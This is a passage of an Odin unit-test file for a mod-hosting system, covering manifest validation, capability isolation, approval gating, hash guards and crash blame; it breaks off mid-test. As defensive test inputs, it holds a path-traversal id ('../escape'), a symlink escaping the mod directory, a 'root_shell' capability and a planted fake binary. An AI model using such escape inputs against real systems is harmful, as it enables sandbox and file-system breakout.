package core

import "base:runtime"
import "core:fmt"
import "core:os"
import "core:strings"
import "core:sys/posix"
import "core:testing"
import "core:time"

// Cross-file helper used by mod_surfaces_test.odin and mod_exec_test.odin.
@(private = "package")
mod_test_require_host_bin :: proc(t: ^testing.T) -> (string, bool) {
	bin := "build/deckhand-mod-host"
	if !os.is_file(bin) {
		testing.expect(t, false, "build/deckhand-mod-host is missing: run ./build.sh test")
		return "", false
	}
	return bin, true
}

// ---- Composable LIFO testing.cleanup fixture & helpers ----

@(private = "file")
Mh_Teardown :: struct {
	prev_state:  State,
	prev_events: proc(Event),
	with_socket: bool,
}

@(private = "file")
Mh_Fx :: struct {
	root, dir, sock_dir: string,
}

@(private = "file")
mh_fx_init :: proc(t: ^testing.T, tag: string, no_spawn := true, with_socket := false, with_overlays := false, dial := Safety_Dial.Balanced) -> (fx: Mh_Fx, alloc: runtime.Allocator) {
	heap := runtime.heap_allocator()
	context.allocator = heap

	// LIFO step 1 (runs VERY LAST): flush temp_allocator only after all cleanups finish.
	testing.cleanup(t, proc(_: rawptr) {
		context.allocator = runtime.heap_allocator()
		free_all(context.temp_allocator)
	}, nil)

	// LIFO step 2: temp root removed AFTER hosts, sockets, ledger, and sync workers stop.
	root := tk_dir(t, fmt.tprintf("mh-%s", tag))
	data := fmt.tprintf("%s/data", root)
	home := fmt.tprintf("%s/home", root)
	sock_dir := fmt.tprintf("%s/sock", root)
	for sub in ([7]string{data, home, sock_dir, fmt.tprintf("%s/claude", root), fmt.tprintf("%s/pi", root), fmt.tprintf("%s/codex", root), fmt.tprintf("%s/copilot", root)}) {
		os.make_directory_all(sub)
	}

	// LIFO step 3: isolate ALL data/home/harness environment variables & home_root.
	tk_env(t, "DECKHAND_DATA_DIR", data)
	tk_env(t, "HOME", home)
	tk_env(t, "CLAUDE_CONFIG_DIR", fmt.tprintf("%s/claude", root))
	tk_env(t, "PI_CODING_AGENT_DIR", fmt.tprintf("%s/pi", root))
	tk_env(t, "CODEX_HOME", fmt.tprintf("%s/codex", root))
	tk_env(t, "COPILOT_HOME", fmt.tprintf("%s/copilot", root))
	tk_home(t, data)

	// LIFO step 4 (runs FIRST): clear hooks, stop hosts/socket, reset subsystems, restore State.
	td := new(Mh_Teardown, heap)
	td^ = {
		prev_state  = state,
		prev_events = window.test_event,
		with_socket = with_socket,
	}
	testing.cleanup(t, proc(p: rawptr) {
		heap := runtime.heap_allocator()
		context.allocator = heap
		td := (^Mh_Teardown)(p)
		memory_write_set_fail_hook(nil)
		ledger_write_fail_hook = nil
		window.test_event = td.prev_events
		mod_host_reset()
		delete(state.mod_actions)
		state.mod_actions = {}
		delete(state.mod_prompt.items)
		state.mod_prompt = {}
		if td.with_socket do socket_stop()
		memory_sync_reset()
		ledger_reset()
		harness_overlays_reset()
		for &n in state.notices.items do notice_free(&n)
		delete(state.notices.items)
		state.notices = {}
		state = td.prev_state
		free(td, heap)
	}, td)

	_ = tk_reset()
	ledger_reset(data)
	if with_overlays do harness_overlays_reset(data)
	mod_host_reset(data, no_spawn = no_spawn)
	state.settings.mods_enabled = true
	state.settings.mods_paused = false
	state.settings.dial_mods = dial

	if with_socket {
		testing.expect(t, socket_start(sock_dir), "socket_start failed")
	}
	return {root = root, dir = data, sock_dir = sock_dir}, heap
}

@(private = "file")
mh_check :: proc(t: ^testing.T, label := "", loc := #caller_location) {
	if err := mod_host_state_check(); err != "" {
		testing.expectf(t, false, "mod_host_state_check(%s): %s", label, err, loc = loc)
	}
}

@(private = "file")
mh_toml :: proc(id: string, created_by := "user", caps := `"display"`, ver := "1.0") -> string {
	return fmt.tprintf("id = \"%s\"\nversion = \"%s\"\napi = 1\ncreated_by = \"%s\"\ncapabilities = [%s]\n", id, ver, created_by, caps)
}

@(private = "file")
mh_write_disk_mod :: proc(dir, id, toml, lua: string) {
	mod_dir := fmt.tprintf("%s/mods/%s", dir, id)
	_ = os.make_directory_all(mod_dir, {.Read_User, .Write_User, .Execute_User})
	_ = os.write_entire_file(fmt.tprintf("%s/%s", mod_dir, MOD_MANIFEST_FILE), transmute([]u8)toml)
	_ = os.write_entire_file(fmt.tprintf("%s/%s", mod_dir, MOD_ENTRY_FILE), transmute([]u8)lua)
}

@(private = "file")
mh_cold_restart :: proc(dir: string, after_crash := false, dial := Safety_Dial.Balanced, reset_overlays := false, reset_ledger := false) {
	if reset_ledger do ledger_reset(dir)
	if reset_overlays do harness_overlays_reset(dir)
	mod_host_reset(dir, no_spawn = true)
	state.settings.mods_enabled = true
	state.settings.mods_paused = false
	state.settings.dial_mods = dial
	mod_host_on_startup(after_crash = after_crash)
}

@(private = "file")
mh_add_inert_host :: proc(shared: bool, ids: ..string) {
	heap := runtime.heap_allocator()
	list := make([dynamic]string, 0, len(ids), heap)
	for id in ids do append(&list, strings.clone(id, heap))
	append(&mod_host.hosts, Mod_Host_Proc{keepalive_fd = -1, shared = shared, mod_ids = list})
}

@(private = "file")
mh_block_overlays :: proc(path: string) -> bool {
	return strings.has_suffix(path, HARNESS_OVERLAYS_FILE)
}

@(private = "file")
mh_seed_active_pin :: proc(t: ^testing.T, fx: Mh_Fx) -> Harness_Row {
	ui := Caller{kind = .UI}
	state.settings.dial_mods = .Free
	testing.expect(t, run_command(Mod_Propose{id = "pins", manifest_toml = mh_toml("pins", caps = `"harness_overlay"`), init_lua = "return 1"}, ui).ok)
	testing.expect(t, run_command(Mod_Approve{id = "pins"}, ui).ok)
	row, rok := harness_row("pi-subagents")
	testing.expect(t, rok, "pi-subagents row must exist")
	body := `{"v":1,"overlays":[{"overlay_id":"ov1","owner_kind":"mod","mod_id":"pins","harness":"pi","row_id":"pi-subagents","status":"active","min_version":"0.95.0"}]}`
	testing.expect(t, tk_write(fmt.tprintf("%s/%s", fx.dir, HARNESS_OVERLAYS_FILE), body))
	testing.expect_value(t, harness_effective_row(row).min_version, "0.95.0")
	return row
}

// File-local event/hook capture state for tests.
@(private = "file")
mh_sec_seen_action: bool
@(private = "file")
mh_sec_seen_other: bool
@(private = "file")
mh_prompt_fin: string
@(private = "file")
mh_undo_writes: int

// ---- 1. Manifest parsing, isolation policy, host binary path, and ledger admission ----

@(test)
mod_manifest_isolation_and_admission_contracts :: proc(t: ^testing.T) {
	fx, alloc := mh_fx_init(t, "manifest-admit", with_overlays = true)
	context.allocator = alloc

	Witness :: enum {
		Manifest_Valid, Manifest_Reject, Symlink_Escape, Invalid_UTF8,
		Cap_Display, Cap_Isolated, Bin_Not_Data_Dir,
		Admission_Gate, Admission_Disable_Fail_Open, Exe_Digest_Restored,
	}
	hit: bit_set[Witness]

	// 1. Table-driven manifest parse & validation matrix.
	good := `
id = "hello_mod"
version = "1.0.0"
api = 1
name = "Hello Mod"
description = "A test mod"
created_by = "agent"
claim = "shows greeting"
metric = "clicks"
enabled = true
capabilities = ["display", "read_state"]
`
	m, ok, err := mod_manifest_parse(good, expected_id = "hello_mod", allocator = context.temp_allocator)
	testing.expectf(t, ok, "valid mod.toml should parse: %s", err)
	testing.expect_value(t, mod_manifest_check(m), "")
	testing.expect_value(t, m.id, "hello_mod")
	testing.expect_value(t, m.version, "1.0.0")
	testing.expect_value(t, m.api, 1)
	testing.expect_value(t, m.created_by, "agent")
	testing.expect_value(t, m.capabilities, Mod_Caps{.Display, .Read_State})
	hit += {.Manifest_Valid}

	Bad_Manifest :: struct { label, src, expected_id: string }
	bad_cases := [?]Bad_Manifest{
		{"unknown_cap", "id = \"x\"\nversion = \"1\"\napi = 1\ncapabilities = [\"root_shell\"]\n", ""},
		{"dir_mismatch", good, "other_id"},
		{"invalid_id", "id = \"../escape\"\nversion = \"1\"\napi = 1\n", ""},
	}
	for bc in bad_cases {
		_, bok, _ := mod_manifest_parse(bc.src, expected_id = bc.expected_id, allocator = context.temp_allocator)
		testing.expectf(t, !bok, "manifest case %s must be rejected", bc.label)
		hit += {.Manifest_Reject}
	}

	// Invalid UTF-8 in init.lua refused so config JSON matches approved bytes verbatim.
	testing.expect(t, mod_validate_lua_source("local s = \"\xff\"") != "", "invalid UTF-8 must be rejected")
	hit += {.Invalid_UTF8}

	// Symlink init.lua escaping mods/<id> refused.
	mods_root := fmt.tprintf("%s/sym_mods", fx.root)
	mod_dir := fmt.tprintf("%s/sym_mod", mods_root)
	outside := fmt.tprintf("%s/outside.lua", fx.root)
	_ = os.make_directory_all(mod_dir, {.Read_User, .Write_User, .Execute_User})
	_ = os.write_entire_file(outside, transmute([]u8)string("return 1"))
	_ = os.write_entire_file(fmt.tprintf("%s/mod.toml", mod_dir), transmute([]u8)string("id = \"sym_mod\"\nversion = \"1\"\napi = 1\n"))
	_ = posix.symlink(strings.clone_to_cstring(outside, context.temp_allocator), strings.clone_to_cstring(fmt.tprintf("%s/init.lua", mod_dir), context.temp_allocator))
	_, _, lok, lerr := mod_snapshot_read(mods_root, "sym_mod", false, context.temp_allocator)
	testing.expectf(t, !lok, "symlink init.lua must be refused (err=%s)", lerr)
	hit += {.Symlink_Escape}

	// 2. Exhaustive isolation policy over every Mod_Cap + host binary path safety.
	testing.expect(t, mod_is_display_only({.Display}))
	testing.expect(t, mod_is_display_only({.Display, .Read_State, .Focus}))
	testing.expect_value(t, mod_host_mode_for_caps({.Display, .Read_State, .Focus}), Mod_Host_Mode.Shared_Display)
	hit += {.Cap_Display}
	for cap in Mod_Cap {
		if cap in MOD_DISPLAY_ONLY_CAPS do continue
		testing.expectf(t, !mod_is_display_only({.Display, cap}), "cap %v must not be display-only", cap)
		testing.expect_value(t, mod_host_mode_for_caps({.Display, cap}), Mod_Host_Mode.Isolated)
		hit += {.Cap_Isolated}
	}
	fake_in_data := fmt.tprintf("%s/deckhand-mod-host", fx.dir)
	_ = os.write_entire_file(fake_in_data, transmute([]u8)string("#!/bin/sh\n"))
	testing.expect(t, mod_host_bin_find(context.temp_allocator) != fake_in_data, "mod_host_bin_find must NEVER resolve from <data_dir>")
	hit += {.Bin_Not_Data_Dir}

	// 3. Ledger admission precedes install, approval, revert, and overlay; Disable remains fail-open.
	ui := Caller{kind = .UI}
	state.settings.dial_mods = .Strict
	proposal := Mod_Propose{id = "example", manifest_toml = mh_toml("example", created_by = "agent", ver = "1"), init_lua = "return 1"}
	testing.expect(t, run_command(proposal, {kind = .Control}).ok)
	lpath := ledger_file_path()
	exhausted := `{"v":1,"next_change_id":9223372036854775807,"entries":[],"changes":[]}`
	testing.expect(t, tk_write(lpath, exhausted))
	ledger_reset(fx.dir)

	testing.expect(t, run_command(proposal, {kind = .Control}).ok, "duplicate parked candidate is a no-op")
	new_prop := Mod_Propose{id = "unwritten", manifest_toml = mh_toml("unwritten", created_by = "agent", ver = "1"), init_lua = "return 1"}
	testing.expect(t, !run_command(new_prop, ui).ok && !os.exists(fmt.tprintf("%s/mods/unwritten", fx.dir)))
	r := mod_host.mods["example"]
	testing.expect(t, !run_command(Mod_Approve{id = "example"}, ui).ok && r.has_candidate && !r.has_approved)
	proposal.init_lua = "return 2"
	testing.expect(t, !run_command(proposal, ui).ok)
	bytes, berr := os.read_entire_file(fmt.tprintf("%s/%s", r.dir, MOD_ENTRY_FILE), context.temp_allocator)
	testing.expect(t, berr == nil && string(bytes) == "return 1")
	testing.expect(t, !run_command(Mod_Revert{id = "example"}, ui).ok && r.hold == .None)
	testing.expect(t, !run_command(Harness_Overlay_Set{harness = .Pi, row_id = "pi-subagents", install_cmd = "pi install example"}, ui).ok)
	testing.expect(t, !os.exists(fmt.tprintf("%s/%s", fx.dir, HARNESS_OVERLAYS_FILE)))
	hit += {.Admission_Gate}

	disabled := run_command(Mod_Disable{id = "example"}, ui)
	testing.expect(t, disabled.ok && r.hold == .Disabled && strings.contains(disabled.data, "Not recorded"))
	lbytes, lerr2 := os.read_entire_file(lpath, context.temp_allocator)
	testing.expect(t, lerr2 == nil && string(lbytes) == exhausted)
	hit += {.Admission_Disable_Fail_Open}
	mh_check(t, "after_admission_disable")

	// 4. Rejected install restores executable mode in directory digest.
	_ = os.remove(lpath)
	ledger_reset(fx.dir)
	exe_prop := Mod_Propose{id = "exe_mod", manifest_toml = mh_toml("exe_mod", ver = "1"), init_lua = "return 1"}
	if !testing.expect(t, run_command(exe_prop, ui).ok) do return
	exe_dir := mod_host.mods["exe_mod"].dir
	exe_file := fmt.tprintf("%s/%s", exe_dir, MOD_ENTRY_FILE)
	testing.expect(t, posix.chmod(strings.clone_to_cstring(exe_file, context.temp_allocator), posix.S_IRWXU) == .OK)
	before, _, _, _ := ledger_hash_path(exe_dir)
	ledger_write_fail_hook = proc() -> bool {return true}
	exe_prop.init_lua = "return 2"
	testing.expect(t, !run_command(exe_prop, ui).ok)
	ledger_write_fail_hook = nil
	after, _, _, _ := ledger_hash_path(exe_dir)
	testing.expect(t, before == after, "executable mode participates in directory digest")
	hit += {.Exe_Digest_Restored}
	mh_check(t, "end_manifest_admission")

	for w in Witness do testing.expectf(t, w in hit, "witness %v never executed", w)
}

// ---- 2. Safety dial, caller authority, hash guard, approved-source config, drift, and hold stickiness ----

@(test)
mod_lifecycle_dial_approval_and_holds :: proc(t: ^testing.T) {
	fx, alloc := mh_fx_init(t, "dial-holds")
	context.allocator = alloc

	Witness :: enum {
		Strict_Pending, Balanced_Display_Auto, Balanced_Elev_Pending, Free_Elev_Auto,
		Approve_Auth_Refused, Approve_UI_Isolated, Web_Disable_Revokes,
		User_Overwrite_In_Mem, User_Overwrite_On_Disk, Disk_Elev_Pending,
		Reload_Keeps_Pending, Hash_Guard_Stale, Approved_Source_Config, Drift_Check,
		Enable_Vs_Promote, Hold_Sticky_Propose_And_Recreate,
	}
	hit: bit_set[Witness]

	ui := Caller{kind = .UI}
	web := Caller{kind = .UI, web = true}
	ctl := Caller{kind = .Control}
	lua := "deck.log('hi')\n"

	// 1. Safety Dial matrix: Strict, Balanced (display vs elevated), Free.
	state.settings.dial_mods = .Strict
	r_s := run_command(Mod_Propose{id = "disp_mod", manifest_toml = mh_toml("disp_mod", created_by = "agent"), init_lua = lua, why = "strict"}, ctl)
	testing.expect(t, r_s.ok && strings.contains(r_s.data, `"status":"pending_approval"`))
	hit += {.Strict_Pending}

	// Reload on a pending mod under Strict must NOT promote it.
	r_rel := run_command(Mod_Reload{id = "disp_mod"}, ui)
	testing.expect(t, r_rel.ok && strings.contains(r_rel.data, `"status":"pending_approval"`))
	hit += {.Reload_Keeps_Pending}

	state.settings.dial_mods = .Balanced
	r_bd := run_command(Mod_Propose{id = "disp_mod", manifest_toml = mh_toml("disp_mod", created_by = "agent"), init_lua = lua, why = "bal"}, ctl)
	testing.expect(t, r_bd.ok && strings.contains(r_bd.data, `"status":"loaded"`) && strings.contains(r_bd.data, `"host_mode":"shared_display"`))
	hit += {.Balanced_Display_Auto}

	r_be := run_command(Mod_Propose{id = "elev_mod", manifest_toml = mh_toml("elev_mod", created_by = "agent", caps = `"display", "run_process"`), init_lua = lua}, ctl)
	testing.expect(t, r_be.ok && strings.contains(r_be.data, `"status":"pending_approval"`))
	hit += {.Balanced_Elev_Pending}

	// mod_approve is .User_Here only (web/control refused; local UI succeeds in isolated mode).
	testing.expect(t, !run_command(Mod_Approve{id = "elev_mod"}, web).ok && !run_command(Mod_Approve{id = "elev_mod"}, ctl).ok)
	hit += {.Approve_Auth_Refused}
	r_app := run_command(Mod_Approve{id = "elev_mod"}, ui)
	testing.expect(t, r_app.ok && strings.contains(r_app.data, `"status":"loaded"`) && strings.contains(r_app.data, `"host_mode":"isolated"`))
	hit += {.Approve_UI_Isolated}
	mh_check(t, "after_elev_approve")

	// Web emergency disable revokes .Mod token immediately.
	tid, has_tid := socket_mod_token_id_for_test("elev_mod")
	_, alive_before := socket_mod_token_live(tid)
	testing.expect(t, has_tid && tid != 0 && alive_before)
	testing.expect(t, run_command(Mod_Disable{id = "elev_mod"}, web).ok)
	_, alive_after := socket_mod_token_live(tid)
	testing.expect(t, !alive_after, "mod_disable must revoke .Mod token immediately")
	hit += {.Web_Disable_Revokes}

	// Free dial auto-loads elevated agent mod.
	state.settings.dial_mods = .Free
	r_free := run_command(Mod_Propose{id = "free_mod", manifest_toml = mh_toml("free_mod", created_by = "agent", caps = `"display", "run_process"`), init_lua = lua}, ctl)
	testing.expect(t, r_free.ok && strings.contains(r_free.data, `"status":"loaded"`))
	hit += {.Free_Elev_Auto}

	// 2. User-owned protection (both in-memory and cold on-disk before scan) + untracked disk elevated mod.
	testing.expect(t, run_command(Mod_Propose{id = "user_mod", manifest_toml = mh_toml("user_mod"), init_lua = lua}, ui).ok)
	testing.expect(t, !run_command(Mod_Propose{id = "user_mod", manifest_toml = mh_toml("user_mod", created_by = "agent", ver = "2.0"), init_lua = lua}, ctl).ok)
	hit += {.User_Overwrite_In_Mem}

	mh_write_disk_mod(fx.dir, "disk_user", mh_toml("disk_user"), "return 1\n")
	testing.expect(t, !run_command(Mod_Propose{id = "disk_user", manifest_toml = mh_toml("disk_user", created_by = "agent", ver = "2.0"), init_lua = "return 2\n"}, ctl).ok)
	hit += {.User_Overwrite_On_Disk}

	state.settings.dial_mods = .Balanced
	mh_write_disk_mod(fx.dir, "dropped_elev", mh_toml("dropped_elev", caps = `"display", "run_process"`), "return 1\n")
	mod_host_on_startup()
	testing.expect(t, mod_host.mods["dropped_elev"] != nil && mod_status(mod_host.mods["dropped_elev"]) == .Pending_Approval)
	hit += {.Disk_Elev_Pending}
	mh_check(t, "after_disk_scan")

	// 3. Candidate hash guard, approved-source-only config JSON, and Mod_Check drift.
	state.settings.dial_mods = .Strict
	lua_v1 := "deck.log('approved_v1')\n"
	testing.expect(t, run_command(Mod_Propose{id = "guarded", manifest_toml = mh_toml("guarded", created_by = "agent"), init_lua = lua_v1}, ctl).ok)
	cand_hash := strings.clone(mod_host.mods["guarded"].candidate.hash, context.temp_allocator)
	testing.expect_value(t, len(cand_hash), 64)
	r_stale := run_command(Mod_Approve{id = "guarded", hash = strings.repeat("0", 64, context.temp_allocator)}, ui)
	testing.expect(t, !r_stale.ok && strings.contains(r_stale.error, "changed") && mod_status(mod_host.mods["guarded"]) == .Pending_Approval)
	hit += {.Hash_Guard_Stale}
	testing.expect(t, run_command(Mod_Approve{id = "guarded", hash = cand_hash}, ui).ok && mod_status(mod_host.mods["guarded"]) == .Loaded)

	_ = os.write_entire_file(fmt.tprintf("%s/mods/guarded/init.lua", fx.dir), transmute([]u8)string("deck.log('EVIL_UNAPPROVED_DISK_EDIT')\n"))
	mods_arr := [1]^Mod_Record{mod_host.mods["guarded"]}
	cfg := mod_host_build_config_json("/tmp/fake.sock", posix.FD(9), mods_arr[:], context.temp_allocator)
	testing.expect(t, strings.contains(cfg, "approved_v1") && !strings.contains(cfg, "EVIL_UNAPPROVED_DISK_EDIT") && !strings.contains(cfg, `"dir":`))
	hit += {.Approved_Source_Config}

	testing.expect(t, run_command(Mod_Check{}, ui).ok)
	testing.expect(t, mod_host.mods["guarded"].drift && mod_status(mod_host.mods["guarded"]) == .Out_Of_Band && mod_host.mods["guarded"].approved.lua_src == lua_v1)
	hit += {.Drift_Check}
	mh_check(t, "after_drift")

	// 4. Held mod with pending elevated update: re-enable by v1 hash keeps v2 pending; approve by v2 promotes.
	state.settings.dial_mods = .Balanced
	testing.expect(t, run_command(Mod_Propose{id = "held_mod", manifest_toml = mh_toml("held_mod", created_by = "agent", ver = "1"), init_lua = "deck.on('ready', function() end)\n"}, ctl).ok)
	rec := mod_host.mods["held_mod"]
	v1_hash := strings.clone(rec.approved.hash, context.temp_allocator)
	testing.expect(t, run_command(Mod_Disable{id = "held_mod"}, ui).ok && rec.hold == .Disabled)
	testing.expect(t, run_command(Mod_Propose{id = "held_mod", manifest_toml = mh_toml("held_mod", created_by = "agent", caps = `"display", "run_process"`, ver = "2"), init_lua = "deck.on('ready', function() end) -- v2\n"}, ctl).ok)
	testing.expect(t, rec.hold == .Disabled && rec.has_candidate)
	v2_hash := strings.clone(rec.candidate.hash, context.temp_allocator)
	testing.expect(t, v2_hash != v1_hash)
	testing.expect(t, run_command(Mod_Approve{id = "held_mod", hash = v1_hash}, ui).ok)
	testing.expect(t, rec.hold == .None && rec.has_candidate && .Run_Process not_in rec.approved.manifest.capabilities && rec.approved.hash == v1_hash)
	testing.expect(t, run_command(Mod_Approve{id = "held_mod", hash = v2_hash}, ui).ok)
	testing.expect(t, !rec.has_candidate && .Run_Process in rec.approved.manifest.capabilities && rec.approved.hash == v2_hash)
	hit += {.Enable_Vs_Promote}
	mh_check(t, "after_enable_vs_promote")

	// 5. Hold stickiness under Free dial across agent propose, dir delete + reload, recreate + reload.
	state.settings.dial_mods = .Free
	testing.expect(t, run_command(Mod_Propose{id = "sticky", manifest_toml = mh_toml("sticky", created_by = "agent"), init_lua = "return 1\n"}, ctl).ok)
	testing.expect(t, run_command(Mod_Disable{id = "sticky"}, ui).ok && mod_host.mods["sticky"].hold == .Disabled)
	toml_v2 := mh_toml("sticky", created_by = "agent", ver = "2.0")
	testing.expect(t, run_command(Mod_Propose{id = "sticky", manifest_toml = toml_v2, init_lua = "return 2\n"}, ctl).ok)
	testing.expect(t, mod_host.mods["sticky"].hold == .Disabled && !mod_should_run(mod_host.mods["sticky"]))

	sdir := fmt.tprintf("%s/mods/sticky", fx.dir)
	_ = os.remove_all(sdir)
	testing.expect(t, run_command(Mod_Reload{}, ui).ok && mod_host.mods["sticky"] != nil && mod_host.mods["sticky"].hold == .Disabled)
	mh_write_disk_mod(fx.dir, "sticky", toml_v2, "return 3\n")
	testing.expect(t, run_command(Mod_Reload{}, ui).ok && mod_host.mods["sticky"].hold == .Disabled && !mod_should_run(mod_host.mods["sticky"]))
	testing.expect(t, run_command(Mod_Approve{id = "sticky"}, ui).ok && mod_host.mods["sticky"].hold == .None && mod_should_run(mod_host.mods["sticky"]))
	hit += {.Hold_Sticky_Propose_And_Recreate}
	mh_check(t, "end_dial_holds")

	for w in Witness do testing.expectf(t, w in hit, "witness %v never executed", w)
}

// ---- 3. Crash-pause, idle-exit, corrupt/oversized state, reload errors, blame, shared crash, revert & restart ----

@(test)
mod_crash_blame_reload_and_revert_lifecycle :: proc(t: ^testing.T) {
	bin, bin_ok := mod_test_require_host_bin(t)
	if !bin_ok do return

	fx, alloc := mh_fx_init(t, "crash-blame")
	context.allocator = alloc

	Witness :: enum {
		Crash_Zero_Mods, Crash_Resume_And_Idle, Corrupt_State_Fail_Closed,
		Oversized_State_No_Revive, Corrupt_Toml_Reload, Syntax_Reload_All_Holds,
		Report_Error_Blame, Shared_Crash_No_UAF, Revert_Shared_And_Restart,
	}
	hit: bit_set[Witness]
	ui := Caller{kind = .UI}

	// 1. Crash-pause with 0 mods + hc.previous == "crash": Resume must unpause cleanly without extra notice.
	saved_prev := hc.previous
	testing.cleanup(t, proc(p: rawptr) {
		heap := runtime.heap_allocator()
		prev := (^string)(p)^
		if hc.previous != prev {
			delete(hc.previous, heap)
			hc.previous = prev
		}
		free(p, heap)
	}, new_clone(saved_prev, alloc))
	hc.previous = strings.clone("crash", alloc)
	mh_cold_restart(fx.dir, after_crash = true)
	testing.expect(t, state.settings.mods_paused)
	notices_zero := len(state.notices.items)
	testing.expect(t, run_command(Set_Mods_Paused{paused = false}, ui).ok && !state.settings.mods_paused)
	testing.expect_value(t, len(state.notices.items), notices_zero)
	testing.expect(t, strings.contains(run_command(Mod_List{}, ui).data, `"paused":false`))
	delete(hc.previous, alloc)
	hc.previous = saved_prev
	hit += {.Crash_Zero_Mods}

	// 2. Crash-pause with installed mod + resume + core_idle_facts stays idle with live mod host.
	testing.expect(t, run_command(Mod_Propose{id = "resume_mod", manifest_toml = mh_toml("resume_mod"), init_lua = "return 1\n"}, ui).ok)
	before_notices := len(state.notices.items)
	mh_cold_restart(fx.dir, after_crash = true)
	testing.expect(t, state.settings.mods_paused && len(state.notices.items) > before_notices && strings.contains(state.notices.items[len(state.notices.items) - 1].title, "crash"))
	testing.expect(t, run_command(Set_Mods_Paused{paused = false}, ui).ok)
	rl := run_command(Mod_List{}, ui)
	testing.expect(t, strings.contains(rl.data, `"id":"resume_mod"`) && strings.contains(rl.data, `"status":"loaded"`))
	state.settings.web_access = false
	append(&mod_host.hosts, Mod_Host_Proc{pid = 999999, keepalive_fd = -1, shared = true})
	append(&mod_host.hosts[0].mod_ids, strings.clone("resume_mod", alloc))
	testing.expect_value(t, mod_host_running_count(), 1)
	f := core_idle_facts()
	since: time.Tick
	t0 := time.tick_now()
	testing.expect(t, !core_idle_due(&since, f, t0))
	testing.expect(t, core_idle_due(&since, f, time.tick_add(t0, CORE_IDLE_EXIT + time.Second)))
	mh_check(t, "after_idle_check")
	hit += {.Crash_Resume_And_Idle}

	// 3. Corrupt mod-state.json quarantined to mod-state.json.bad-* and fails closed even under Free dial.
	mh_write_disk_mod(fx.dir, "auto_mod", mh_toml("auto_mod"), "return 1\n")
	testing.expect(t, tk_write(mod_state_path(), "{not valid json!!!"))
	mh_cold_restart(fx.dir, dial = .Free)
	testing.expect(t, mod_host.mods["auto_mod"] != nil && mod_host.mods["auto_mod"].hold == .Disabled && !mod_should_run(mod_host.mods["auto_mod"]))
	entries, derr := os.read_all_directory_by_path(fx.dir, context.temp_allocator)
	testing.expect(t, derr == nil)
	found_bad := false
	for e in entries do if strings.has_prefix(e.name, "mod-state.json.bad-") { found_bad = true; break }
	testing.expect(t, found_bad, "corrupt mod-state.json must be quarantined")
	mh_check(t, "after_corrupt_state")
	hit += {.Corrupt_State_Fail_Closed}

	// 4. Oversized mod-state.json (5000 held entries) must not revive a blamed mod after restart.
	_ = os.remove_all(fmt.tprintf("%s/mods", fx.dir))
	_ = os.remove(mod_state_path())
	mod_host_reset(fx.dir, no_spawn = true)
	state.settings.dial_mods = .Balanced
	testing.expect(t, run_command(Mod_Propose{id = "faulty", manifest_toml = mh_toml("faulty", ver = "1"), init_lua = "return 1"}, ui).ok)
	sb := strings.builder_make(context.temp_allocator)
	fmt.sbprintf(&sb, `{{"v":1,"mods":{{"faulty":{{"hold":"none","approved_hash":"%s"}}`, mod_host.mods["faulty"].approved.hash)
	for i in 0 ..< 5000 do fmt.sbprintf(&sb, `,"held%d":{{"hold":"disabled"}}`, i)
	strings.write_string(&sb, "}}")
	testing.expect(t, tk_write(mod_state_path(), strings.to_string(sb)))
	mh_cold_restart(fx.dir)
	testing.expect(t, mod_should_run(mod_host.mods["faulty"]))
	mod_host.mods["faulty"].error_count = MOD_BLAME_LIMIT - 1
	mod_host_record_use("faulty")
	testing.expect(t, mod_record_error("faulty", "third error"))
	testing.expect(t, !mod_host.metrics_dirty && mod_host.last_metrics_save != {})
	mh_cold_restart(fx.dir)
	testing.expect(t, !mod_should_run(mod_host.mods["faulty"]), "stale approval must not revive blamed mod")
	hit += {.Oversized_State_No_Revive}

	// 5. Corrupt mod.toml reload + 3-error report blame + Reload All syntax check preserving holds & approved.
	_ = os.remove_all(fmt.tprintf("%s/mods", fx.dir))
	_ = os.remove(mod_state_path())
	mod_host_reset(fx.dir, no_spawn = true)
	for id in ([]string{"flaky", "hold_dis", "hold_blm", "good_mod"}) {
		testing.expect(t, run_command(Mod_Propose{id = id, manifest_toml = mh_toml(id), init_lua = "return 1\n"}, ui).ok)
	}
	_ = os.write_entire_file(fmt.tprintf("%s/mods/flaky/mod.toml", fx.dir), transmute([]u8)string("not valid toml"))
	testing.expect(t, !run_command(Mod_Reload{id = "flaky"}, ui).ok && mod_status(mod_host.mods["flaky"]) == .Loaded)
	hit += {.Corrupt_Toml_Reload}

	mc_flaky := Caller{kind = .Mod, mod_id = "flaky", mod_caps = {.Display}}
	for i in 1 ..= MOD_BLAME_LIMIT {
		re := run_command(Mod_Report_Error{error = fmt.tprintf("boom %d", i), kind = "handler"}, mc_flaky)
		want := i == MOD_BLAME_LIMIT ? `"disabled":true` : `"disabled":false`
		testing.expect(t, re.ok && strings.contains(re.data, want))
	}
	testing.expect_value(t, mod_status(mod_host.mods["flaky"]), Mod_Status.Disabled_Blame)
	hit += {.Report_Error_Blame}

	testing.expect(t, run_command(Mod_Disable{id = "hold_dis"}, ui).ok)
	for _ in 0 ..< MOD_BLAME_LIMIT do _ = mod_record_error("hold_blm", "crash")
	mod_host_set_bin_override(bin)
	_ = os.write_entire_file(fmt.tprintf("%s/mods/good_mod/init.lua", fx.dir), transmute([]u8)string("local broken = (\n"))
	testing.expect(t, run_command(Mod_Reload{}, ui).ok)
	testing.expect(t, mod_host.mods["hold_dis"].hold == .Disabled && mod_host.mods["hold_blm"].hold == .Blamed)
	testing.expect(t, mod_host.mods["good_mod"].has_approved && mod_host.mods["good_mod"].approved.lua_src == "return 1\n" && mod_should_run(mod_host.mods["good_mod"]))
	mod_host_set_bin_override("")
	mh_check(t, "after_reload_all_syntax")
	hit += {.Syntax_Reload_All_Holds}

	// 6. Real forked shared-host crash triggering 3rd error without UAF.
	testing.expect(t, run_command(Mod_Propose{id = "m1", manifest_toml = mh_toml("m1"), init_lua = "return 1\n"}, ui).ok)
	testing.expect(t, run_command(Mod_Propose{id = "m2", manifest_toml = mh_toml("m2"), init_lua = "return 1\n"}, ui).ok)
	mod_host.mods["m1"].error_count = 2
	pid := posix.fork()
	if pid == 0 do posix._exit(1)
	testing.expect(t, pid > 0, "fork failed")
	crash_ids := make([dynamic]string, 0, 2, alloc)
	append(&crash_ids, strings.clone("m1", alloc), strings.clone("m2", alloc))
	append(&mod_host.hosts, Mod_Host_Proc{pid = i32(pid), keepalive_fd = -1, shared = true, mod_ids = crash_ids})
	deadline := time.tick_add(time.tick_now(), 2 * time.Second)
	for time.tick_diff(time.tick_now(), deadline) > 0 {
		mod_host_tick()
		if mod_status(mod_host.mods["m1"]) == .Disabled_Blame do break
		time.sleep(5 * time.Millisecond)
	}
